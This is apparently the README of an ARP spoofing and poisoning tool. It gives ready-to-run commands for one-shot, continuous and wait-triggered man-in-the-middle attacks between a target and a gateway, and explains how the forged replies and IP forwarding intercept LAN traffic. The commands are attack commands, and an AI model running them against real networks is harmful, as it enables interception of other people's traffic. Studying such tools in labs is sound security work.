# arp-spoof
## Overview

`arp-spoof` is a network utility that demonstrates ARP (Address Resolution Protocol) spoofing and poisoning attacks. It allows you to impersonate another device on a LAN network by crafting and sending malicious ARP packets, effectively performing a man-in-the-middle attack.

---

## Building

```bash
make
```

---

## Usage

### Basic Syntax

```bash
sudo ./arp-spoof --attackermac aa:bb:cc:dd:ee:ff --targetip 10.0.0.2 --targetmac aa:bb:cc:dd:ee:ff  --gateip 10.0.0.1 --gatemac aa:bb:cc:dd:ee:ff
```

## Flags
- `-p`, `--poison`
- `-v`, `--verbose`
- `-w`, `--wait`
- `-s <value>`, `--sleep <value>`	

### Examples
#### Example 1: Simple ARP spoofing attack
```bash
sudo ./arp-spoof --attackermac aa:bb:cc:dd:ee:ff --targetip 10.0.0.2 --targetmac aa:bb:cc:dd:ee:ff  --gateip 10.0.0.1 --gatemac aa:bb:cc:dd:ee:ff
```
**sends two arp replies to gateway and to target** 
#### Example 2: ARP poisoning attack (continuous)
```bash
sudo ./arp-spoof -p --attackermac aa:bb:cc:dd:ee:ff --targetip 10.0.0.2 --targetmac aa:bb:cc:dd:ee:ff  --gateip 10.0.0.1 --gatemac aa:bb:cc:dd:ee:ff
```
**sends continuous arp replies to gateway and to target**
#### Example 3: Wait until target requests gateway mac and vise-versa
```bash
sudo ./arp-spoof -w -p --attackermac aa:bb:cc:dd:ee:ff --targetip 10.0.0.2 --targetmac aa:bb:cc:dd:ee:ff  --gateip 10.0.0.1 --gatemac aa:bb:cc:dd:ee:ff
```
**waits until gateway or target asks about eachother and perform attack**

## Valid IP Address Formats
- Dotted Decimal: 10.0.0.1
- Hexadecimal: 0x0A000001
- Integer (Decimal): 167772161
- Hostname: localhost

---
## How It Works

1. The program waits for an ARP request from the target device asking about the source IP address
2. When detected, it crafts a malicious ARP reply claiming to be the source IP
3. The reply contains the attacker's MAC address instead of the legitimate one
4. The target device updates its ARP cache with the false mapping
5. In poisoning mode, it continuously sends these false replies to maintain the attack
6. The attack works in both directions (full duplex).
7. The program also sets up ip forwarding + changes the policy for forwarding to accept
8. Monitor the network on attacker vm with a network analyzer.

## Cleanup

Press `Ctrl+C` to stop the program gracefully and restore arp caches on both devices.


**⚠️ WARNING:** This tool is for educational purposes only.
